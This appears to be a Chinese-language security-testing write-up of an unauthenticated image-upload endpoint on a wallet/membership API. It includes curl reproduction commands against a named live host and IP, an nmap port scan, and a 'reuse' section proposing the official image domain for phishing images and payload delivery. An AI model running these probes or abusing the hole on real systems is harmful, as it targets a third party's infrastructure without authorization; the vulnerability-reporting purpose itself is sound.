# /api/Wallet/upload 零鉴权图片上传 + 官方图片域匿名公开托管

## 结论（一句话）
自研会员/钱包 API 的 `/api/Wallet/upload` 动作漏挂 token 鉴权中间件：零凭据即可写文件，
文件由独立官方图片域匿名公开读取；但扩展名白名单 + 图片内容校验都在，**不能**拿任意后缀/脚本执行。

## 前置条件
- 目标可达，无需账号 / Cookie / Token
- 上传字段名 `file`（与前端 uni.uploadFile 的 `name="file"` 一致）
- 文件必须是**真图片**，且扩展名在白名单内（生产实测 png / jpg / jpeg / gif / bmp / webp 均可；大写 .PNG 被接受并归一化为小写）
- 开发实例白名单更宽：另收 zip / rar / mp4 / mp3（见 §7），但 html / svg 两端都拒
- 本机若有 HTTP 代理，务必 `--noproxy '*'`，否则可能拿到代理页/TLS 重置 → 假阴性

## 1) 零凭据上传

```bash
# 70 字节 1x1 PNG
python3 - <<'EOF'
import base64
open('t1.png','wb').write(base64.b64decode(
 'iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mP8z8BQDwAEhQGAhKmMIQAAAABJRU5ErkJggg=='))
EOF

curl -sS --noproxy '*' -D- -X POST 'https://<API_HOST>/api/Wallet/upload' \
     -F 'file=@t1.png;type=image/png'
```

命中回显（HTTP/2 200，无任何凭据）：

```json
{"code":200,"msg":"ok","time":"1794279652",
 "data":{"url":"/uploads/20261110/2cd8bde463f5d82aae0f0cec061d6b8f.png"}}
```

响应头含 `Access-Control-Allow-Origin: *`。
文件名规则：`/uploads/<yyyyMMdd>/<md5(文件内容)>.<ext>` —— 可据此在本地校验一致性
（`md5sum 上传的本地文件` 应与返回路径中的文件名一致）。

## 2) 回读：文件在独立官方图片域匿名公开

同一路径在 API 域上 404，实际由独立图片域（nginx 静态根）提供服务：

```bash
curl -sS --noproxy '*' -D- -o out.png \
  'https://<IMG_HOST>/uploads/20261110/2cd8bde463f5d82aae0f0cec061d6b8f.png'
# HTTP/1.1 200 OK
# Content-Type: image/png
# Content-Length: 70
# Access-Control-Allow-Origin: *
md5sum out.png   # == 2cd8bde463f5d82aae0f0cec061d6b8f
```

无 Cookie、无 Referer，任何人可读 → 非预期写入 + 官方域公开托管。
回包含 `Server: nginx` 与 `acw_tc=...`（前置阿里云 WAF）；API 域同路径 404
（content-length: 146），说明落盘根在图片域，而写入动作由 API 域零鉴权触发。

## 3) 阴性对照（证明不是"什么都收"的假成功）

| 输入 | 回显 |
|---|---|
| `t.txt` / `t.html` / `t.svg` / `t.svgz` / `t1.php` / `t.phtml` / `t.xhtml` / `t.xml` / `t.ico` / `t.tiff` / `t.avif` / `t.jpe` / `t.apng` / 无后缀 | `{"code":0,"msg":"上传文件格式受限制"}` |
| HTML 文本，filename 改名 `t_nonimg.png` | `{"code":0,"msg":"上传文件不是有效的图片文件"}` |
| `t_upper.PNG` | 接受，落地扩展名归一化为 `.png` |

完整后缀矩阵（2026-11-10 复验，生产）：**允许** png / jpg / jpeg / gif / bmp / webp（均 200 落地）；
**拒绝** html / htm / svg / svgz / php / phtml / txt / xhtml / xml / ico / tiff / avif / jpe / apng
（均「上传文件格式受限制」）。
结论：扩展名白名单 + 图片内容校验**都生效**，不要在这条链上继续赌任意后缀写入 / 目录解析 /
command execution validation。

## 4) 鉴权口径对照（说明是 action 级遗漏）

```bash
curl -sS --noproxy '*' -X POST 'https://<API_HOST>/api/Wallet/uploadTheRechargeRecord'
# 82B: {"code":0,"msg":"token 过期,请重新登录。"}
```

同一 `/api/Wallet/*` 命名空间下其余动作均要求 token，只有 `upload` 零鉴权 →
路由/中间件白名单式漏配，而不是整站无鉴权。**这条对照是定级的关键**，后续遇到同类
「/api/<模块>/<action>」结构时，先挑 1~2 个兄弟 action 做鉴权基线，再逐个试，能直接把
"设计如此"和"漏挂"区分开。

## 5) 影响与边界
- 已确证：非预期文件写入；在官方图片域上匿名托管任意（合规）图片内容 → 钓鱼图、
  违规内容托管、CDN/存储资源滥用；图片解析链（内容校验实现）本身是后续暴露面。
- 未确证：任意后缀写入、目录可执行、可直接获取命令执行 —— 均被白名单/内容校验挡住。
- 记账用 md5 命名：凭据复用验证/去重时可用上传同一内容 → 同一 URL，判断后端是否纯内容寻址
  （也说明同内容重复上传不会新增对象）。

## 6) 复用提示：这条上传能承载什么、不能承载什么
- 能承载：任意**合法图片**（含带 EXIF/元数据的图片），可作为官方域下的图片托管、钓鱼素材、
  投递入口；可作为其它验证链路的"官方域可信落地页"素材，但**不能**直接渲染 HTML/SVG。
- 不能承载：HTML / SVG / SVGZ / PHP / JS / 压缩模板等可执行或可渲染为文档的内容 ——
  白名单按扩展名先行拦截，再叠加图片魔数/解码校验，双写、改 Content-Type、改名均无效。
  （注意：开发实例收 zip/rar/mp4/mp3，但 html/svg 仍拒；zip 只落地为 .zip 静态文件，
  不会被解包，也不能当页面加载。）
- 若后续需要"官方域托管可渲染页面"，必须另找 serving 面（签名 ContentType、CDN 映射、
  文档态载体），不要在同一个 upload 动作上加密变换浪费时间。

## 7) 同族开发实例：devapi / devimage（同一 upload 动作，118.31.40.84）

2026-11-10 16:32 CST 实测（`curl --http1.1 -k`，Host/SNI = devapi.st.xunying.co）：

```bash
# 上传（无 token），实际打 IP + Host 头即可
curl -sk --http1.1 -X POST -H 'Host: devapi.st.xunying.co' \
  -F 'file=@probe12909.png;type=image/png' https://118.31.40.84/api/Wallet/upload
# {"code":200,"msg":"ok","time":"1794299546",
#  "data":{"url":"/uploads/20261110/63349bbca1b4b657cef7ef67cd2367c1.png"}}

# 回读（换 serving 域）
curl -sk -H 'Host: devimage.st.xunying.co' \
  -o got.png -w '%{http_code} %{size_download} %{content_type}\n' \
  https://118.31.40.84/uploads/20261110/63349bbca1b4b657cef7ef67cd2367c1.png
# 200 103 image/png   → md5(got.png) == 63349bbca1b4b657cef7ef67cd2367c1
```

- 生成：103 字节有效 PNG + 尾部标记，md5 = `63349bbca1b4b657cef7ef67cd2367c1`；
  落地文件名与内容 md5 一致 ⇒ 与生产同一实现（内容寻址命名）。
- 同主机同盘：devapi 与 devimage 都在 118.31.40.84，upload 直接写进 devimage 静态根。
- **白名单差异（唯一实质差异）**：除图片外还收 `zip` / `rar` / `mp4` / `mp3`；
  `.zip` 内容即使是 PNG 也 200 落地（仅扩展名变 `.zip`，md5 不变）。
  `.html` / `.svg`（内容为 PNG）→ `{"code":0,"msg":"上传文件格式受限制"}` —— **dev 也挂不了
  HTML 页面 / iframe**，这条植入路线在 dev/prod 两端一致证否。
- 文档根对照（同路径 `/uploads/20261110/63349...png`）：
  | Host | 结果 |
  |---|---|
  | devimage.st.xunying.co | 200 image/png 103B（唯一 serving 面） |
  | devapi.st.xunying.co | 404，548B nginx 默认页 |
  | devh5.st.xunying.co | 404，548B |
  | image.st.xunying.co（生产图床） | 404，548B ⇒ dev/prod 图床互相独立 |
- 端口面：`nmap -Pn -sS -p-` 仅 80/443 syn-ack，其余 65532 filtered，无面板/DB 暴露。
- 定级：dev 实例因只影响开发环境 + 不能承载 HTML → low；生产同构条目为 medium。